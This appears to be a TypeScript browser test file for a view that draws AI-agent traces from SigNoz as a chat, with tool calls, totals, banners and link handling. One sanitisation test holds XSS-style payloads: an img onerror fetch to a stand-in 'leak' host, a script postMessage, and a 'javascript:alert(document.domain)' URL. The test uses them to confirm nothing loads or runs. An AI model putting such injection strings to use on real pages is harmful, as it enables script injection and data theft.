// The thread page as a reader sees it in a host: the conversation it draws,
// the totals over it, and what it says when it cannot draw one. Each case
// runs in a 700 px frame in the light theme and a 360 px frame in the dark one.

import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { after, test } from "node:test";

import { FAULT_TEXT, RESULT_WAIT_MS } from "../src/shared/fallbacks.ts";
import { LONG_ANSWER, TRACE, conversation, llm, message, midway, output, result, silent, span, text, unanswered } from "../src/thread/fixtures.ts";
import { LATE_RESULT, MAX_TEXT_LENGTH, NO_AI_SPANS, OPEN_FAILED, OPEN_LABEL, SILENT_NOTE, buildView, endNote, partialBanner } from "../src/thread/model.ts";
import type { Thread } from "../src/thread/model.ts";
import { THEME_FAILS, announcedDuring, closeBrowser, draw, inEachFrame, liveTexts, settle, show, texts } from "./harness.ts";
import type { Frame, Show } from "./harness.ts";

after(closeBrowser);

function threadIn(frame: Frame, extra: Partial<Show> = {}): Show {
	return { view: "thread", width: frame.width, theme: frame.theme, ...extra };
}

const input = { traceId: TRACE };
const call = { input, result: result({ spans: conversation() }) as Record<string, unknown> };

test("the conversation reads as a chat: a dated turn, the prompt on the right, the work as one line, and the reply on the left", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), call);
		await shown.frame.waitForSelector(".turn");
		assert.deepEqual(await texts(shown.frame, ".chat-header .title"), ["support-agent"], label);
		// Turns are an ordered list, named for assistive tech, with a time between them for the eye.
		assert.deepEqual(await shown.frame.$$eval(".turn > h2.sr-only", (nodes) => nodes.map((node) => node.textContent)), ["Turn 1, Dec 14, 10:00:00", "Turn 2, Dec 14, 10:00:07"], label);
		assert.deepEqual(await texts(shown.frame, ".divider-time"), ["Dec 14, 10:00:00", "Dec 14, 10:00:07"], label);
		// The system message is a closed pill; the user's words are a bubble that says who speaks.
		assert.deepEqual(await texts(shown.frame, ".turn:nth-child(1) > .pill > summary"), ["System prompt"], label);
		assert.equal(await shown.frame.$eval(".turn:nth-child(1) > .pill", (node) => (node as HTMLDetailsElement).open), false, label);
		assert.deepEqual(await shown.frame.$$eval(".turn:nth-child(1) > .row.user .bubble", (nodes) => nodes.map((node) => node.textContent)), ["User:I was charged twice for order ord_7719, please refund the duplicate charge."], label);
		const prompt = await shown.frame.$eval(".turn:nth-child(1) > .row.user .bubble", (node) => node.getBoundingClientRect());
		const reply = await shown.frame.$eval(".turn:nth-child(1) > .reply .bubble", (node) => node.getBoundingClientRect());
		assert.ok(prompt.right > reply.right - 1 && prompt.left > reply.left, `${label}: the prompt sits right of the reply`);
		// The work is one line: how long, and each tool with its mark; a failed step opens it.
		assert.deepEqual(await texts(shown.frame, ".turn:nth-child(1) .work > summary"), ["Worked for 6.66 slookup_order✓ donerefund_payment✕ failedfailed"], label);
		assert.equal(await shown.frame.$eval(".turn:nth-child(1) .work", (node) => (node as HTMLDetailsElement).open), true, label);
		// The reply: its words, and a quiet receipt under them.
		assert.deepEqual(await texts(shown.frame, ".turn:nth-child(1) > .reply .bubble .text"), ["I could not refund the duplicate charge: the card network timed out. Please try again in a few minutes."], label);
		assert.deepEqual(await texts(shown.frame, ".turn:nth-child(1) > .reply .receipt"), ["gpt-4o · answered in 1.2 s · 1,180 in / 61 out tokens"], label);
		// What the reply was sent again stays behind a small disclosure, not above it.
		assert.deepEqual(await texts(shown.frame, ".turn:nth-child(1) > .reply .context > summary"), ["Context sent with this reply: 5 earlier messages sent again, 1 new message"], label);
		assert.deepEqual(await texts(shown.frame, ".turn > .moved, .turn > .row > .column > .moved"), [], `${label}: a moved-result line sits above a reply`);
		await settle(shown, label);
	});
});

test("on the rail, each tool call sits with its result and the span that ran it, and an error is marked in words", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), call);
		await shown.frame.waitForSelector(".work[open] .rail");
		const steps = await shown.frame.$$eval(".turn:nth-child(1) .rail > .step", (nodes) =>
			nodes.map((node) => ({
				head: node.querySelector(".step-head")?.textContent,
				error: node.querySelector(".status-message")?.textContent ?? "",
			})),
		);
		assert.deepEqual(
			steps.map((step) => step.head),
			[
				"+0Agent span: invoke_agent support-agentsupport-agent · 9.38 s",
				"+5 msModel call: chat gpt-4ogpt-4o · 1.9 s · 812 in / 41 out tokens · $0.00243",
				"+1.91 sTool call: lookup_order120 ms",
				"+2.04 sModel call: chat gpt-4ogpt-4o · 1.6 s · 1,010 in / 52 out tokens",
				"+3.65 sTool call: refund_payment3 s✕ failed",
			],
			label,
		);
		assert.equal(steps[4].error, "card network timeout", label);
		// The failed step opens on its arguments and result; a step that went well keeps them closed.
		assert.equal(await shown.frame.$eval(".rail > .step.failed .io-box", (node) => (node as HTMLDetailsElement).open), true, label);
		assert.deepEqual(await texts(shown.frame, ".rail > .step.failed .io .inline-result"), ["error: card network timeout"], label);
		await shown.frame.click(".rail > .step:nth-child(3) .io-box > summary");
		await shown.frame.waitForSelector(".rail > .step:nth-child(3) .io-box[open] .result-body");
		assert.ok((await texts(shown.frame, ".rail > .step:nth-child(3) .result-body .json"))[0].includes(`"order_id": "ord_7719"`), label);
		// What the second model call was sent again, and the result it received that is drawn with its call, are inside its step.
		await shown.frame.click(".rail > .step:nth-child(4) .context > summary");
		await shown.frame.waitForSelector(".rail > .step:nth-child(4) .context[open]");
		assert.deepEqual(await texts(shown.frame, ".rail > .step:nth-child(4) .context > summary"), ["Input: 3 earlier messages sent again, 1 new message"], label);
		assert.deepEqual(await texts(shown.frame, ".rail > .step:nth-child(4) .context > .quiet-message > .moved"), ["Result of lookup_order: shown with its call."], label);
		// The calls the context sent again keep the span that ran them.
		assert.deepEqual(await texts(shown.frame, ".rail > .step:nth-child(4) .context .call .ran"), ["ran in execute_tool lookup_order, 120 ms"], label);
		await settle(shown, label);
	});
});

test("a result captured from SigNoz draws its prompt, its tool call with the result, and its reply", async () => {
	const captured = JSON.parse(readFileSync(new URL("../src/thread/fixtures/captured.json", import.meta.url), "utf8")) as Record<string, unknown>;
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), { input: { traceId: "0b84fef47beb49a6a6a5bda4f72ffa26" }, result: captured });
		await shown.frame.waitForSelector(".turn");
		assert.deepEqual(await texts(shown.frame, ".chat-header .title"), ["e2e-agent"], label);
		assert.deepEqual(await texts(shown.frame, ".row.user .bubble .text"), ["Where is order ord_7719?"], label);
		assert.deepEqual(await texts(shown.frame, ".reply .bubble .text"), ["Order ord_7719 has shipped."], label);
		// All went well, so the work is closed.
		assert.equal(await shown.frame.$eval(".work", (node) => (node as HTMLDetailsElement).open), false, label);
		await shown.frame.click(".work > summary");
		await shown.frame.waitForSelector(".work[open] .rail");
		assert.deepEqual(await texts(shown.frame, ".rail code.step-name"), ["lookup_order"], label);
		await shown.frame.click(".rail .io-box > summary");
		await shown.frame.waitForSelector(".rail .io-box[open] .result-body");
		assert.ok((await texts(shown.frame, ".rail .io-box .result-body"))[0].includes(`"status": "shipped"`), label);
		await settle(shown, label);
	});
});

test("the totals sit on top in one strip, and a long reply shows its start until the reader asks for the rest", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), call);
		await shown.frame.waitForSelector(".totals");
		const totals = await shown.frame.$$eval(".total", (rows) => rows.map((row) => `${row.querySelector("dt")?.textContent}: ${row.querySelector("dd")?.textContent}`));
		assert.deepEqual(totals, ["LLM calls: 4", "Tool calls: 2", "Models: gpt-4o", "Tokens: 4,310 in / 380 out", "Cache tokens: 1,024 read / 0 write", "Cost: $0.01853", "Duration: 9.38 s", "Errors: 1 span in the trace, 1 shown here"], label);

		const answer = ".turn:nth-child(2) > .reply .bubble";
		assert.deepEqual(await texts(shown.frame, `${answer} .text`), [`${LONG_ANSWER.slice(0, MAX_TEXT_LENGTH)}…`], label);
		await shown.frame.focus(`${answer} .more`);
		await shown.page.keyboard.press("Enter");
		await shown.frame.waitForSelector(`${answer} .more[aria-expanded=true]`);
		assert.deepEqual(await texts(shown.frame, `${answer} .text`), [LONG_ANSWER], label);
		assert.deepEqual(await texts(shown.frame, `${answer} .more`), ["Show less"], label);
		await settle(shown, label);
	});
});

test("the page shows no scrollbar while the host sizes the frame to it, and its own once it is taller than the host makes the frame", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), call);
		await shown.frame.waitForSelector(".turn");
		const bar = (): Promise<string> => shown.frame.evaluate(() => getComputedStyle(document.documentElement).scrollbarWidth);
		const becomes = (width: string): Promise<unknown> => shown.frame.waitForFunction((want) => getComputedStyle(document.documentElement).scrollbarWidth === want, width);
		// The test host lets the frame grow to 6000px, which the conversation fits: a scrollbar here would only flash while the frame catches up.
		assert.equal(await bar(), "none", label);

		// A limit just over the page: opening the system message makes the page taller than the frame gets, and closing it fits again.
		const height = await shown.frame.$eval("#app", (app) => Math.ceil(app.getBoundingClientRect().height));
		await shown.change({ containerDimensions: { width: frame.width, maxHeight: height + 20 } });
		assert.equal(await bar(), "none", label);
		await shown.frame.click("details.pill > summary");
		await becomes("auto");
		await shown.frame.click("details.pill > summary");
		await becomes("none");
		// Safe-area insets pad the page past the limit without changing what it holds.
		await shown.change({ safeAreaInsets: { top: 30, right: 0, bottom: 30, left: 0 } });
		await becomes("auto");
		await shown.change({ safeAreaInsets: { top: 0, right: 0, bottom: 0, left: 0 } });
		await becomes("none");

		// A fixed height under the page scrolls; a host that names no height does not.
		await shown.change({ containerDimensions: { width: frame.width, height: height - 20 } });
		await becomes("auto");
		// The test host grows the frame whatever limit it names, so the case holds the frame to that height itself: the wheel then reaches what is under its edge.
		await shown.page.$eval("iframe", (node, limit) => (node.style.maxHeight = `${limit}px`), height - 20);
		// The wheel goes to the host page until the frame's own layout has the smaller height.
		await shown.frame.waitForFunction(() => document.documentElement.scrollHeight > window.innerHeight);
		await shown.page.mouse.move(frame.width / 2, 200);
		await shown.page.mouse.wheel(0, 400);
		await shown.frame.waitForFunction(() => window.scrollY > 0);
		await shown.page.$eval("iframe", (node) => (node.style.maxHeight = ""));
		await shown.change({ containerDimensions: { width: frame.width } });
		await becomes("none");
		await settle(shown, label);
	});
});

test("a thread whose spans record no messages says so once and opens on what the agent did", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), { input, result: result({ spans: silent() }) as Record<string, unknown> });
		await shown.frame.waitForSelector(".turn");
		assert.deepEqual(await texts(shown.frame, ".notice"), [SILENT_NOTE], label);
		assert.equal(await shown.frame.$$eval(".bubble", (nodes) => nodes.length), 0, `${label}: an empty bubble`);
		assert.equal(await shown.frame.$eval(".work", (node) => (node as HTMLDetailsElement).open), true, label);
		assert.equal((await texts(shown.frame, ".rail > .step")).length, 7, label);
		assert.deepEqual(await texts(shown.frame, ".rail > .step.failed code.step-name"), ["refund_payment"], label);
		assert.deepEqual(await texts(shown.frame, ".card-note"), [], `${label}: a row repeats that its span records no messages`);
		await settle(shown, label);
	});
});

test("a turn with no prompt draws the work and the reply without an empty user bubble", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), { input, result: result({ spans: midway() }) as Record<string, unknown> });
		await shown.frame.waitForSelector(".turn");
		assert.equal(await shown.frame.$$eval(".row.user", (nodes) => nodes.length), 0, label);
		assert.deepEqual(await texts(shown.frame, ".reply .bubble .text"), ["Order ord_7719 was charged twice; I can refund one charge."], label);
		assert.deepEqual(await texts(shown.frame, ".work > summary"), ["Worked for 100 mslookup_order✓ done"], label);
		await settle(shown, label);
	});
});

test("a turn with no reply opens its work and draws no empty agent bubble", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), { input, result: result({ spans: unanswered() }) as Record<string, unknown> });
		await shown.frame.waitForSelector(".turn");
		assert.equal(await shown.frame.$$eval(".reply", (nodes) => nodes.length), 0, label);
		assert.equal(await shown.frame.$eval(".work", (node) => (node as HTMLDetailsElement).open), true, label);
		assert.equal((await texts(shown.frame, ".rail > .step")).length, 5, label);
		await settle(shown, label);
	});
});

test("work that went well starts closed and opens on a failed step", async () => {
	const calm = conversation()
		.filter((each) => each.span_id !== "tool2")
		.map((each) => ({ ...each, has_error: false, status_code_string: "Ok" }));
	await inEachFrame(async (frame, label) => {
		const quiet = await draw(threadIn(frame), { input, result: result({ spans: calm }) as Record<string, unknown> });
		await quiet.frame.waitForSelector(".turn");
		assert.equal(await quiet.frame.$eval(".work", (node) => (node as HTMLDetailsElement).open), false, label);
		// The disclosure opens from the keyboard.
		await quiet.frame.focus(".work > summary");
		await quiet.page.keyboard.press("Enter");
		await quiet.frame.waitForSelector(".work[open] .rail");
		await settle(quiet, `${label} calm`);

		const failing = await draw(threadIn(frame), call);
		await failing.frame.waitForSelector(".turn");
		assert.equal(await failing.frame.$eval(".work", (node) => (node as HTMLDetailsElement).open), true, label);
		assert.ok(await failing.frame.$eval(".work.failed .rail > .step.failed", (node) => (node as HTMLElement).offsetParent !== null), `${label}: the failed step is not in sight`);
		await settle(failing, `${label} failing`);
	});
});

const MORE = { hasMore: true, nextCall: { tool: "signoz_get_trace_details", arguments: { traceId: TRACE, view: "thread", cursor: "c" } } };
// Written as a URL parser would not: the view must send the host the server's address, not a rewritten one.
const WEB_URL = `HTTPS://SigNoz.Example.com:443/trace/${TRACE}?tab=thread`;
const NO_LINKS = "#app img, #app a, #app script, #app [src], #app [href]";

// The words are the model's (model.test.ts pins them); these cases check where and when the page draws them.
function modelOf(sent: Record<string, unknown>): Thread {
	const view = buildView(input, sent, "en-US");
	assert.equal(view.kind, "thread");
	return (view as Extract<typeof view, { kind: "thread" }>).thread;
}

/** The banner's heading and lines as the model words them for this result, never empty. */
function bannerOf(sent: Record<string, unknown>, linkable: boolean): string[] {
	const words = partialBanner(modelOf(sent), linkable, "en-US");
	assert.ok(words, "the model has no banner for a partial result");
	return [words.heading, ...words.lines];
}

/** The partial banner's heading and lines as the page shows them, or [] when it shows none. */
async function banner(shown: Awaited<ReturnType<typeof draw>>): Promise<string[]> {
	return texts(shown.frame, "section.partial > *");
}

test("a partial conversation opens with a banner between the totals and the first turn and ends with a marker; a complete one has neither", async () => {
	const more = result({ spans: conversation(), pagination: MORE }) as Record<string, unknown>;
	await inEachFrame(async (frame, label) => {
		const partial = await draw(threadIn(frame), { input, result: more });
		await partial.frame.waitForSelector(".turn");
		assert.deepEqual(await banner(partial), bannerOf(more, false), label);
		// A region named by its heading, between the totals and the first turn.
		assert.equal(await partial.frame.$eval("section.partial", (node) => document.getElementById(node.getAttribute("aria-labelledby") ?? "")?.textContent), "Partial conversation", label);
		const [totals, box, first] = await Promise.all([".totals", "section.partial", ".turn"].map((selector) => partial.frame.$eval(selector, (node) => node.getBoundingClientRect().toJSON() as DOMRect)));
		assert.ok(totals.bottom <= box.top && box.bottom <= first.top, `${label}: the banner is not between the totals and the first turn`);
		assert.deepEqual(await texts(partial.frame, ".end-note"), [endNote(modelOf(more))], label);
		assert.equal(await partial.frame.$eval("#app", (app) => app.lastElementChild?.className), "end-note", label);
		assert.deepEqual(await texts(partial.frame, ".panel-note"), [], label);
		await settle(partial, `${label} partial`);

		const whole = await draw(threadIn(frame), call);
		await whole.frame.waitForSelector(".turn");
		assert.deepEqual(await banner(whole), [], label);
		assert.deepEqual(await texts(whole.frame, ".end-note"), [], label);
		await settle(whole, `${label} whole`);
	});
});

test("values shortened to fit are a quiet note apart from the banner: alone with every span, beside it when more follow", async () => {
	const cut = result({ spans: conversation(), truncatedFieldCount: 3 }) as Record<string, unknown>;
	const both = result({ spans: conversation(), truncatedFieldCount: 3, pagination: MORE }) as Record<string, unknown>;
	assert.equal(modelOf(cut).notes.length, 1, "the model has one note for shortened values");
	await inEachFrame(async (frame, label) => {
		const alone = await draw(threadIn(frame), { input, result: cut });
		await alone.frame.waitForSelector(".turn");
		assert.deepEqual(await banner(alone), [], label);
		assert.deepEqual(await texts(alone.frame, ".panel-note"), modelOf(cut).notes, label);
		await settle(alone, `${label} cut`);

		const beside = await draw(threadIn(frame), { input, result: both });
		await beside.frame.waitForSelector(".turn");
		assert.deepEqual(await banner(beside), bannerOf(both, false), label);
		assert.deepEqual(await texts(beside.frame, ".panel-note"), modelOf(both).notes, label);
		assert.equal(await beside.frame.$$eval("section.partial .panel-note", (nodes) => nodes.length), 0, `${label}: the note on shortened values is inside the banner`);
		await settle(beside, `${label} partial and cut`);
	});
});

test("a host that opens links gets a button that asks it to open the server's address as sent, by mouse and by keyboard", async () => {
	const linked = result({ spans: conversation(), pagination: MORE, webUrl: WEB_URL }) as Record<string, unknown>;
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame, { host: { openLink: "open" } }), { input, result: linked });
		await shown.frame.waitForSelector(".open-button");
		assert.deepEqual(await texts(shown.frame, "header button"), [OPEN_LABEL], label);
		// The banner points at the button.
		assert.deepEqual(await banner(shown), bannerOf(linked, true), label);
		assert.equal(await shown.frame.$$eval(NO_LINKS, (nodes) => nodes.length), 0, `${label}: the button is a link`);
		await shown.frame.click(".open-button");
		await shown.page.waitForFunction(() => window.host.opened().length === 1);
		await shown.frame.focus(".open-button");
		await shown.page.keyboard.press("Enter");
		await shown.page.waitForFunction(() => window.host.opened().length === 2);
		assert.deepEqual(await shown.opened(), [WEB_URL, WEB_URL], label);
		assert.equal(await shown.frame.$eval(".link-status", (node) => node.textContent), "", `${label}: an opened link says it failed`);
		await settle(shown, label);
	});
});

test("no button without a host that opens links or without an absolute http address, and the banner still says how to read on", async () => {
	const cases: { name: string; host?: Show["host"]; webUrl?: string }[] = [
		{ name: "host without openLinks", host: { capabilities: { serverTools: {}, logging: {} } }, webUrl: WEB_URL },
		{ name: "no webUrl" },
		{ name: "javascript: webUrl", webUrl: "javascript:alert(document.domain)" },
		{ name: "relative webUrl", webUrl: `/trace/${TRACE}?tab=thread` },
	];
	await inEachFrame(async (frame, label) => {
		for (const each of cases) {
			const sent = result({ spans: conversation(), pagination: MORE, ...(each.webUrl === undefined ? {} : { webUrl: each.webUrl }) }) as Record<string, unknown>;
			const shown = await draw(threadIn(frame, { host: each.host }), { input, result: sent });
			await shown.frame.waitForSelector(".turn");
			assert.equal(await shown.frame.$$eval("button.open-button, .link-status", (nodes) => nodes.length), 0, `${label} ${each.name}`);
			assert.deepEqual(await banner(shown), bannerOf(sent, false), `${label} ${each.name}`);
			await settle(shown, `${label} ${each.name}`);
		}
	});
});

test("a host that will not open the link: the page says so, shows the address to copy, and the button tries again", async () => {
	const linked = result({ spans: conversation(), webUrl: WEB_URL }) as Record<string, unknown>;
	for (const refusal of ["isError", "throw"] as const) {
		await inEachFrame(async (frame, label) => {
			const name = `${label} ${refusal}`;
			const shown = await draw(threadIn(frame, { host: { openLink: refusal } }), { input, result: linked });
			await shown.frame.waitForSelector(".open-button");
			await shown.frame.click(".open-button");
			await shown.frame.waitForSelector("[role=status].link-status .link-address");
			assert.deepEqual(await texts(shown.frame, "[role=status].link-status"), [`${OPEN_FAILED} ${WEB_URL}`], name);
			assert.deepEqual(await texts(shown.frame, ".link-address"), [WEB_URL], name);
			assert.equal(await shown.frame.$$eval(NO_LINKS, (nodes) => nodes.length), 0, `${name}: the address is a link`);
			// Still a button to press, and pressing it asks again.
			await shown.frame.click(".open-button");
			await shown.page.waitForFunction(() => window.host.opened().length === 2);
			assert.deepEqual(await shown.opened(), [WEB_URL, WEB_URL], name);
			await shown.frame.waitForSelector("[role=status].link-status .link-address");
			// A redraw for a new locale keeps the address in sight and does not announce the refusal again.
			assert.deepEqual(await announcedDuring(shown.frame, () => shown.change({ locale: "en-GB" })), [], `${name}: announced again after a locale change`);
			assert.deepEqual(await texts(shown.frame, ".open-link .link-address"), [WEB_URL], name);
			await settle(shown, name, { errors: /as the test asked/ });
		});
	}
});

test("only the latest press on the result shown has an outcome: an older answer changes nothing, and a late refusal is still announced", async () => {
	const linked = result({ spans: conversation(), webUrl: WEB_URL }) as Record<string, unknown>;
	const live = "[role=status].link-status";
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame, { host: { openLink: "hold" } }), { input, result: linked });
		await shown.frame.waitForSelector(".open-button");

		// A redraw between a press by keyboard and the refusal: the reader stays on the button, and the refusal fills the live region now on the page, so it is announced.
		await shown.frame.focus(".open-button");
		await shown.page.keyboard.press("Enter");
		await shown.page.waitForFunction(() => window.host.opened().length === 1);
		// The host sizes the frame to the view after it draws: scroll once the page is tall enough to.
		await shown.page.waitForFunction(() => document.documentElement.scrollHeight - window.innerHeight >= 100);
		await shown.page.evaluate(() => window.scrollTo(0, 100));
		assert.equal(await shown.page.evaluate(() => window.scrollY), 100, label);
		assert.deepEqual(await announcedDuring(shown.frame, () => shown.change({ locale: "en-GB" })), [], label);
		assert.equal(await shown.page.evaluate(() => window.scrollY), 100, `${label}: keeping focus on the button scrolled the host page to it`);
		assert.equal(await shown.frame.evaluate(() => document.activeElement === document.querySelector(".open-button")), true, `${label}: the redraw took the reader off the button`);
		await shown.answer(0, "isError");
		assert.deepEqual(await texts(shown.frame, `${live} .link-address`), [WEB_URL], label);
		assert.equal(await shown.frame.$$eval(".link-kept", (nodes) => nodes.length), 0, `${label}: a first refusal is shown outside the live region`);

		// Two presses: the first is refused after the second, which opens. Nothing says the link failed, in either order of answers.
		await shown.frame.click(".open-button");
		await shown.frame.click(".open-button");
		await shown.page.waitForFunction(() => window.host.opened().length === 3);
		await shown.answer(1, "isError");
		assert.deepEqual(await texts(shown.frame, ".link-address"), [], `${label}: an earlier press's refusal shows while the later press waits`);
		await shown.answer(2, "open");
		assert.deepEqual(await texts(shown.frame, ".link-address"), [], `${label}: a link that opened says it failed`);
		await shown.frame.click(".open-button");
		await shown.frame.click(".open-button");
		await shown.page.waitForFunction(() => window.host.opened().length === 5);
		await shown.answer(4, "open");
		await shown.answer(3, "throw");
		assert.deepEqual(await texts(shown.frame, ".link-address"), [], `${label}: an earlier press's refusal shows after a later one opened`);
		// The later press is refused, then the earlier one opens: the refusal is the outcome, and stays.
		await shown.frame.click(".open-button");
		await shown.frame.click(".open-button");
		await shown.page.waitForFunction(() => window.host.opened().length === 7);
		await shown.answer(6, "isError");
		await shown.answer(5, "open");
		assert.deepEqual(await texts(shown.frame, `${live} .link-address`), [WEB_URL], `${label}: an earlier press that opened took away the later press's refusal`);

		// The host replaces the result while that refusal shows: the new drawing starts without it.
		await shown.frame.$eval(".open-button", (button) => button.setAttribute("data-replaced", ""));
		await shown.result(linked);
		await shown.frame.waitForSelector(".open-button:not([data-replaced])");
		assert.deepEqual(await texts(shown.frame, ".link-address"), [], `${label}: the new result keeps the old result's refusal`);

		// A press by keyboard on a result the host then replaces, with no new input before it: the new drawing does not take focus, and the old press's refusal leaves it as the reader has it.
		await shown.frame.focus(".open-button");
		await shown.page.keyboard.press("Enter");
		await shown.page.waitForFunction(() => window.host.opened().length === 8);
		await shown.frame.$eval(".open-button", (button) => button.setAttribute("data-replaced", ""));
		await shown.result(linked);
		await shown.frame.waitForSelector(".open-button:not([data-replaced])");
		assert.equal(await shown.frame.evaluate(() => document.activeElement === document.querySelector(".open-button")), false, `${label}: a new result took focus to its button`);
		await shown.frame.click(".turn:nth-child(1) details.work > summary");
		await shown.answer(7, "isError");
		assert.deepEqual(await texts(shown.frame, ".link-address"), [], `${label}: the new result shows the old press's refusal`);
		assert.equal(await shown.frame.$$eval(".turn:nth-child(1) details.work[open]", (nodes) => nodes.length), 0, `${label}: the old press's answer drew the new result again`);
		await settle(shown, label, { errors: /as the test asked/ });
	});
});

test("markup, an image address, and inline data in a message stay words: no image, no link, no request", async () => {
	const hostile = result({
		spans: [
			span({
				id: "a",
				name: "chat gpt-4o",
				at: 0,
				took: 10,
				attributes: llm(1, 1),
				input: [
					message(
						"user",
						text(`<img src="https://example.invalid/x.png" onerror="fetch('https://example.invalid/leak')"> ![chart](https://example.invalid/chart.png) <a href="https://example.invalid">link</a>`),
						{ type: "uri", modality: "image", uri: "https://example.invalid/cat.png", mime_type: "image/png" },
						{ type: "blob", modality: "image", content: "iVBORw0KGgoAAAANSUhEUg==", mime_type: "image/png" },
					),
				],
				output: [output("stop", text("<script>parent.postMessage('x','*')</script>done"))],
			}),
		],
	}) as Record<string, unknown>;
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), { input, result: hostile });
		await shown.frame.waitForSelector(".turn");
		assert.equal(await shown.frame.$$eval("#app img, #app a, #app script, #app [src], #app [href]", (nodes) => nodes.length), 0, label);
		assert.ok((await texts(shown.frame, ".row.user .bubble .text"))[0].startsWith(`<img src="https://example.invalid/x.png"`), label);
		assert.deepEqual(await texts(shown.frame, ".row.user .bubble .media"), ["Image (image/png) at https://example.invalid/cat.png, not loaded.", "Image (image/png): 24 characters of inline base64 data, not shown."], label);
		await settle(shown, label);
	});
});

test("a long unbroken sender name, role, or part type wraps inside the frame, in the chat and in an opened context", async () => {
	const long = "x".repeat(240);
	const asked = { role: "user", name: long, parts: [text("hi"), { type: long, value: 1 }] };
	const odd = result({
		spans: [
			span({ id: "a", name: "chat", at: 0, took: 10, attributes: llm(1, 1), input: [{ role: "system", name: long, parts: [text("Be brief.")] }, asked], output: [output("stop", text("hello"))] }),
			span({ id: "b", name: "chat", at: 20, took: 10, attributes: llm(1, 1), input: [{ role: "system", name: long, parts: [text("Be brief.")] }, asked, message("assistant", text("hello")), { role: long, parts: [text("more")] }], output: [output("stop", text("ok"))] }),
		],
	}) as Record<string, unknown>;
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame), { input, result: odd });
		await shown.frame.waitForSelector(".reply");
		assert.deepEqual(await texts(shown.frame, ".row.user .sender"), [long], label);
		assert.ok((await texts(shown.frame, ".pill > summary"))[0].includes(long), label);
		for (const context of await shown.frame.$$(".context > summary")) {
			await context.click();
		}
		await shown.frame.waitForSelector(".context[open] .quiet-role");
		assert.ok((await texts(shown.frame, ".context[open] .quiet-role")).some((role) => role.includes(long)), label);
		// settle fails the case when the page scrolls sideways.
		await settle(shown, label);
	});
});

test("a failed call, a trace without AI spans, and a result of another shape each say what happened", async () => {
	await inEachFrame(async (frame, label) => {
		const failed = await draw(threadIn(frame), { input, result: { isError: true, content: [{ type: "text", text: "SigNoz said no" }] } });
		await failed.frame.waitForSelector("[role=alert]");
		assert.deepEqual(await texts(failed.frame, "[role=alert]"), ["Could not read the conversation: SigNoz said no"], label);
		await settle(failed, `${label} error`);

		const empty = await draw(threadIn(frame), { input, result: result({ spans: [] }) as Record<string, unknown> });
		await empty.frame.waitForSelector(".message:not(.pending)");
		assert.deepEqual(await texts(empty.frame, "p.message"), [NO_AI_SPANS], label);
		await settle(empty, `${label} empty`);

		const other = await draw(threadIn(frame), { input, result: { content: [{ type: "text", text: "not json" }] } });
		await other.frame.waitForSelector(".message:not(.pending)");
		assert.deepEqual(await texts(other.frame, "p.message"), ["This result holds no conversation in a shape this view reads."], label);
		await settle(other, `${label} other shape`);

		const unread = await draw(threadIn(frame), { input, result: result({ spans: [...conversation(), { name: "no id" }] }) as Record<string, unknown> });
		await unread.frame.waitForSelector(".turn");
		assert.deepEqual(await texts(unread.frame, ".panel-note"), ["1 span of the result is not in a shape this view can read, so it is left out."], label);
		await settle(unread, `${label} unread`);
	});
});

test("a host that connects and sends no result gets a late message, and the conversation draws when it comes", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await show(threadIn(frame, { clock: true }));
		await shown.frame.waitForSelector(".pending");
		// While it waits, the agent is typing: dots for the eye, words for assistive tech.
		assert.equal(await shown.frame.$$eval(".pending .typing-dot", (dots) => dots.length), 3, label);
		assert.deepEqual(await liveTexts(shown.frame), ["Reading the conversation…"], label);
		await shown.page.clock.runFor(RESULT_WAIT_MS + 1_000);
		assert.deepEqual(await texts(shown.frame, "p.message"), [LATE_RESULT], label);
		// One live region says it, and a redraw for a new locale does not say it again.
		assert.deepEqual(await liveTexts(shown.frame), [LATE_RESULT], label);
		assert.deepEqual(await announcedDuring(shown.frame, () => shown.change({ locale: "en-GB" })), [], `${label}: announced again after a locale change`);
		await shown.input(input);
		await shown.result(call.result);
		await shown.frame.waitForSelector(".turn");
		assert.ok(!(await shown.frame.evaluate(() => document.body.innerText)).includes(LATE_RESULT), `${label}: still says the result is late`);
		await settle(shown, label);
	});
});

test("an error while the conversation is drawn ends in a visible message, and the title stays", async () => {
	// Drawing the work's rail fails.
	const failingCard = `
const real = Element.prototype.setAttribute;
Element.prototype.setAttribute = function (name, value) {
	if (name === "aria-label" && value === "Steps") {
		throw new Error("a card could not be drawn, as the test asked");
	}
	return real.call(this, name, value);
};`;
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame, { breakFrame: failingCard }), call);
		await shown.frame.waitForSelector("[role=alert]");
		assert.deepEqual(await texts(shown.frame, "[role=alert]"), [`Display error: ${FAULT_TEXT}`], label);
		assert.deepEqual(await texts(shown.frame, ".title"), ["support-agent"], label);
		await settle(shown, label, { errors: /as the test asked/, fault: true });
	});
});

test("an error in a host message the view handles ends in a visible message, and the conversation stays", async () => {
	await inEachFrame(async (frame, label) => {
		const shown = await draw(threadIn(frame, { breakFrame: THEME_FAILS }), call);
		await shown.frame.waitForSelector(".turn");
		await shown.frame.evaluate(() => Object.assign(window, { failTheme: true }));
		await shown.change({ theme: frame.theme === "dark" ? "light" : "dark" });
		await shown.frame.waitForSelector("[role=alert]");
		assert.deepEqual(await texts(shown.frame, "[role=alert]"), [`Display error: ${FAULT_TEXT}`], label);
		assert.equal((await texts(shown.frame, ".turn")).length, 2, label);
		await settle(shown, label, { fault: true });
	});
});
